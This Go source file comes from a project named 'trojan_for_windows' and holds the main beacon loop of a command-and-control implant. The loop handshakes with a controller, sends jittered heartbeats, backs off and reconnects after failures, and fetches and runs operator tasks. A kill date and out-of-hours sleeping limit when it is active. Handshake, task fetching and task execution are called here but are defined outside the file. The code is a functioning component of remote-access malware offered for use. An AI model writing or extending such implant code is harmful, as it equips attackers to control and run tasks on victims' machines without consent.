package core

import (
	"errors"
	"time"

	"trojan_for_windows/config"
)

// MainLoop 是四棵模板树统一的主循环：握手、jitter 心跳、失败退避/重握手、
// kill date 与 working hours 检查。只有 0x001 或 kill date 允许正常退出。
func MainLoop() {
	handshakeFailures := 0
	for {
		if config.PROFILE.KillDateReached(time.Now()) {
			return
		}
		if !config.PROFILE.InWorkingHours(time.Now()) {
			sleepFor(config.PROFILE.OutOfHoursSleepSeconds)
			continue
		}
		if err := Handshake(); err != nil {
			handshakeFailures++
			sleepFor(config.PROFILE.Backoff(handshakeFailures))
			continue
		}
		handshakeFailures = 0
		failures := 0
		for {
			if OutRequested() {
				return
			}
			sleepFor(config.PROFILE.SleepDelayBase(CurrentSleep()))
			if config.PROFILE.KillDateReached(time.Now()) {
				return
			}
			if !config.PROFILE.InWorkingHours(time.Now()) {
				break
			}
			// 先补发积压结果，再取任务；失败时留在队列等下一轮。
			FlushResults()
			task, err := TimeSync()
			if err == nil {
				failures = 0
				if task != nil {
					runTask(CurrentBeaconID(), task.Time, func() {
						task_deal(CurrentBeaconID(), task.Type, task.Time, task.TaskContent)
					})
				}
				continue
			}
			if errors.Is(err, ErrReauth) {
				break
			}
			failures++
			if failures >= config.PROFILE.MaxRetry {
				break
			}
			sleepFor(config.PROFILE.Backoff(failures))
		}
	}
}

func sleepFor(sec int) {
	if sec < 1 {
		sec = 1
	}
	time.Sleep(time.Duration(sec) * time.Second)
}
